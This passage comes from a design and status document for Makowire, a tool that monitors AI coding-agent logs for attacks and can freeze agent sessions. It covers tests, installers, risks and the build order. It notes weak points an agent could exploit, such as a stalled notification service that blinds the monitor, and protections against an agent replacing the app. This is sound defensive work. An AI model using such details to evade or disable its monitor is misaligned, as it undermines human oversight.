| 3 | Hostile text in every field of a log stayed text. Code added to the page, web requests, other pages and other commands were all refused |
| 4 | Three dummy programs were frozen, resumed and ended through the app, and recorded. Cancel, closing the question and a stray Enter all did nothing. It runs the same code as the command line. Not tried on a real session yet |
| 5 | Windows: a copy under another name, for one user, was installed, started and removed without leftovers in the app list, start menu or folder. The real one, for all users, was installed by a person and works; normal programs can only read its folder. The installer of 0.2.0-beta.3 was installed by a person too, and works. Removing the app was tried on GitHub's computer only: its folder was gone afterwards. Linux: the package for Arch was installed, started and removed without leftovers. The one for Debian and Ubuntu was built, but only its contents checked. On macOS the app was installed from its disk image and stayed open, also on GitHub's computer only: nobody has looked at its window yet |
| 6 | Makowire makes none, but WebView2 does: see below |

**How it asks.** The question is a window of the system, opened by the Rust part. The page can neither fill it in nor press it, so log text that got control of the page still couldn't act. On Windows, Cancel is preselected: the usual dialog library preselects the action, where one stray Enter is enough. On Linux that was so too, and Enter froze a dummy program, so there the app makes its own question with Cancel preselected. Enter and Escape then did nothing. macOS gives Enter to the first button, so there the app now asks with Cancel first. Tauri's own dialog plugin can't be used for that: it reports a question that broke off as the second button, which would then be the action. **A person still has to check this on a Mac.** As in section 6.7, a program on the same account can still press buttons.

**Notifications.** One for a new alert, or a new cause of an earlier one, such as another file. None for what was in the logs before the app opened, the same thing once more, silenced alerts and those that share one entry. At most one every 20 seconds, which then stands for all alerts since the last. It holds the rule's title and the project's name only: the system keeps notifications outside Makowire's database and may show them on a locked screen. A click opens the alert. Tested on Windows. On Linux tested with a stand-in for the notification service: text, a click, no service, and one that never answers. The last one kept Makowire from reading, so any program could blind it that way. Now it waits 2 seconds at most, and says so under "What it can see". Not tested on macOS. There, the library asks the person where an app called "use_default" is unless it is told Makowire's identifier first, so the app does that. The uninstaller removes the registry entry with the app's name; without that entry, Windows drops notifications and reports no error.

**Installer.** It installs for all users, in the Programs folder, and so asks for an administrator. That way a program on the same account, such as an agent, can't replace the app, and the app doesn't share a folder with its database. "Delete the application data" in the uninstaller also deletes Makowire's database, which the command line uses too; without that tick, it stays. It is not signed, so Windows warns about it.

**macOS.** The app has a signature without an identity ("ad hoc"). Without any, macOS calls a downloaded app broken. With this one it still warns, and the person has to allow the app in System Settings. Only a paid Apple account changes that.

**Linux.** WebKitGTK's quicker way to draw (DMABUF) left the window empty in WSL, so the app switches it off. Saving a report works. Not tried yet: how it looks on a real Linux desktop, with its own notifications. Tauri puts a library for sound and video (`libgsttauriasset.so`) in the packages, with no way to leave it out. Makowire plays neither. Build the packages for a release on the oldest Ubuntu they should run on, since they need at least its version of glibc.

**WebView2 contacts Microsoft.** On Windows its main process opened a connection to Microsoft within seconds, also with every address blocked for the pages. Microsoft says it always collects "required" diagnostic data and that apps [don't control this](https://learn.microsoft.com/microsoft-edge/webview2/concepts/data-privacy). The app says so on its own screen. The command line doesn't use WebView2.

**To check when 0.2 starts:** Tauri uses the system's own web component (WebView2 on Windows). Test whether that component makes connections of its own, and say so in the docs if it does. Installers without a paid signing certificate may also trigger warnings on Windows and macOS.

## 13. How we know it works

| Question | Target |
|---|---|
| Is it quick to value? | A new user sees their own first scan within 60 seconds of installing |
| Are alerts any good? | At least half are worth opening, measured on real logs |
| Does it miss known attacks? | All attack samples are caught, and known bypasses are listed publicly |
| Is it honest? | Every unreadable record is counted by `sources` |
| Does anyone care? | 5 people outside the project use the desktop app for a week, and 3 keep it |

The last row decides whether 0.3 gets built. No usage data is collected by the app, so this means asking people.

## 14. Risks

| Risk | Likelihood | Plan |
|---|---|---|
| Vendors change local log formats | Certain | Version samples, tolerant parsing, visible "not understood" counts |
| Seen as another log viewer | High | Lead with detections and evidence |
| Too many false alarms | High | Label real alerts before release, and drop weak rules |
| An action hits the wrong process or loses work | Medium | Suspend first, match ID and start time, refuse when unsure, confirm before acting |
| Vendors or SIEMs build this themselves | High | Stay neutral across vendors, which no single vendor will |
| Scope grows too early | High | Section 6.2 is a hard line until 0.1 ships |
| Name conflict | Medium | See below |

The command is `mako`. It is believed to clash with a Linux notification program of the same name (from memory, not checked). So the same program is also installed as `makowire`, for people who already have the other one.

## 15. Decisions to make

The first column has a suggested answer, so work can start without waiting.

| Suggested answer | Question | Needed by |
|---|---|---|
| Apache 2.0, for its patent terms. **Decided** | Which licence? | Done |
| Yes. **Decided.** The command line, the desktop app and the basic rules are open source | Is it open source? | Done |
| Use "Makowire", with the command `mako` | Is the name final? Trademark search first | Public launch |
| Both Claude Code and Codex, Claude Code first | Which sources in 0.1? | Now |
| Small command-line app first, then a desktop app. **Decided** | Which interface comes first? | Done |
| Yes, before the desktop app | Research large commercial rivals and pricing? | 0.2 planning |

Still to research: how a running Codex session is stored and matched to its process, whether one session can be isolated from the network, whether sessions survive a long suspend, Antigravity's hook data, personal chat export formats.

## 16. Build order for 0.1

Each step ends with something that runs.

1. **Setup. Done.** Rust and the C++ build tools, the repository, and CI on three systems. Its first run, on 24 December 2026, passed on all three.
2. **Read one real session. Done.** Claude Code file in, normalised events printed out. Hand-made sample files only: **never commit real logs**.
3. **Store it. Done**, with a first version of `sources`. SQLite, positions, no duplicates after a restart, redaction before writing.
4. **Rules and `scan`. Done.** MW-001 to MW-005 with attack and safe samples, terminal-safe output.
5. **Tune early. Done** (section 8). A second round, confirmed by the owner of the logs, followed in step 9.
6. **Codex.** *Done.* The event format fitted with one addition: which shell reads a command (`tool.shell`), because Codex doesn't say it in the tool's name. No rule was changed for Codex. Checked on two real sessions only, both from the VS Code extension with full access.
7. **Respond. Built**, and tested on harmless dummy processes only. Still to try on a real session: whether it survives a long pause, and what the Claude desktop app does when its session stops answering. `mako` without a command lists running sessions.
8. **The rest of the commands.** Done: `watch`, `report`, `silence`, `purge`, `demo`, `sources` with `--json`, and alerts and source health in `mako` without a command.
9. **Finish. Done.** Version 0.1.0 was published on 25 December 2026, for Windows, macOS and Linux. Section 6.5 is met on Windows, all tests pass on Linux too, a person froze a real Claude Code session on Windows for 51 seconds and resumed it (24 December 2026, 11 of 11 processes), and the README is written. The release notes are in `CHANGELOG.md`. The steps that build the downloads worked on their first run on GitHub, and the published files were checked one by one. The owner searched for the name and found no other Makowire. CI passes on all three systems. Still open: somebody using it on their own Mac (section 6.5, test 11).

## 17. Sources

Read on 23 December 2026. "Summary" means the detail came from a search result or summarised page rather than the full original text, so check it before relying on it.

1. [Claude Code monitoring](https://code.claude.com/docs/en/monitoring-usage)
2. [Codex advanced configuration](https://developers.openai.com/codex/config-advanced) (summary)
3. [Gemini CLI telemetry](https://geminicli.com/docs/cli/telemetry/), including the notice about Antigravity CLI
4. [Claude Code data usage](https://code.claude.com/docs/en/data-usage) (summary)
5. [OpenAI Compliance Platform](https://help.openai.com/en/articles/9261474-compliance-api-for-enterprise-customers)
6. [Elastic: monitoring Claude Code and Cowork](https://www.elastic.co/security-labs/claude-code-cowork-monitoring-otel-elastic)
7. [Datadog: Claude Compliance API integration](https://www.datadoghq.com/blog/cloud-siem-claude-compliance-api-integration) (summary)
8. [Shadow AI discovery buyer's guide](https://www.beri.net/article/shadow-ai-discovery-tools-browser-sse-endpoint-oauth-buyers-guide) (summary)
9. [OpenTelemetry AI conventions](https://github.com/open-telemetry/semantic-conventions-genai)
10. [Antigravity CLI issue 366](https://github.com/google-antigravity/antigravity-cli/issues/366) (summary). One third-party source claims a built-in export exists; unconfirmed
11. [Claude compliance integration design](https://platform.claude.com/docs/en/manage-claude/compliance-integration-patterns)
12. [OWASP Top 10 for Agentic Applications](https://genai.owasp.org/resource/owasp-top-10-for-agentic-applications-for-2026/) (summary)
13. [Cloud Security Alliance note on MITRE ATLAS](https://labs.cloudsecurityalliance.org/research/csa-research-note-atlas-agentic-gap-analysis-20260327/) (summary)
